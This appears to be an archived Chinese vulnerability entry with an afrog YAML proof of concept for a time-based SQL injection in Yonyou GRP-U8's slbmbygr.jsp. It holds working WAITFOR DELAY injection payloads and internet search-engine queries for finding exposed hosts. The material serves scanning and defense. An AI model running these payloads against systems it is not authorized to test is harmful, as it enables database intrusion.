---
title: 'yonyou-grp-u8-slbmbygr-jsp-sqli: 用友GRP-U8 slbmbygr.jsp 存在sql注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-slbmbygr-jsp-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Bh9MmAAqe6iHRRC65st6cuzyCdm50ylEHcCjS-H-CDcvBnAz-ayHMLA-68GDEA0wgXEckiG6pspnG4HRnVyajcyp98JYkc5DqCWkhqmpqxhbet09hd3jeS9YL1Bj02HBs24
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-slbmbygr.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3311
- https://www.cnblogs.com/pursue-security/p/17775852.html
- https://cloud.tencent.com/developer/article/2437309
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-58024
- https://blog.csdn.net/xiaofengdada/article/details/133501005
- https://cn-sec.com/archives/2084365.html
---

# yonyou-grp-u8-slbmbygr-jsp-sqli: 用友GRP-U8 slbmbygr.jsp 存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bh9MmAAqe6iHRRC65st6cuzyCdm50ylEHcCjS-H-CDcvBnAz-ayHMLA-68GDEA0wgXEckiG6pspnG4HRnVyajcyp98JYkc5DqCWkhqmpqxhbet09hd3jeS9YL1Bj02HBs24) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在用友GRP-U8的slbmbygr.jsp 参数存在SQL注入漏洞，由于用友GRP-U8未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。Fofa: app="用友-GRP-U8"Hunter: app.name="用友GRP-U8 OA"ZoomEye: app:"用友GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-slbmbygr-jsp-sqli

info:
  name: 用友GRP-U8 slbmbygr.jsp 存在sql注入漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |
    在用友GRP-U8的slbmbygr.jsp 参数存在SQL注入漏洞，由于用友GRP-U8未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。 
    Fofa: app="用友-GRP-U8"
    Hunter: app.name="用友GRP-U8 OA"
    ZoomEye: app:"用友GRP-U8"
  reference:
    - https://mp.weixin.qq.com/s/sN1JUyPV6WP_RsQIPElYmw
  tags: yonyou,u8,sqli
  created: 2023/12/10

rules:
  r0:
    request:
      method: GET
      path: /u8qx/slbmbygr.jsp?gsdm=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /u8qx/slbmbygr.jsp?gsdm=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: GET
      path: /u8qx/slbmbygr.jsp?gsdm=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: GET
      path: /u8qx/slbmbygr.jsp?gsdm=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-slbmbygr-jsp-sqli-用友grp-u8-slbmbygr-jsp-存在sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-slbmbygr-jsp-sqli-用友grp-u8-slbmbygr-jsp-存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-slbmbygr-jsp-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-slbmbygr.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3311
- https://www.cnblogs.com/pursue-security/p/17775852.html
- https://cloud.tencent.com/developer/article/2437309
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-58024
- https://blog.csdn.net/xiaofengdada/article/details/133501005
- https://cn-sec.com/archives/2084365.html
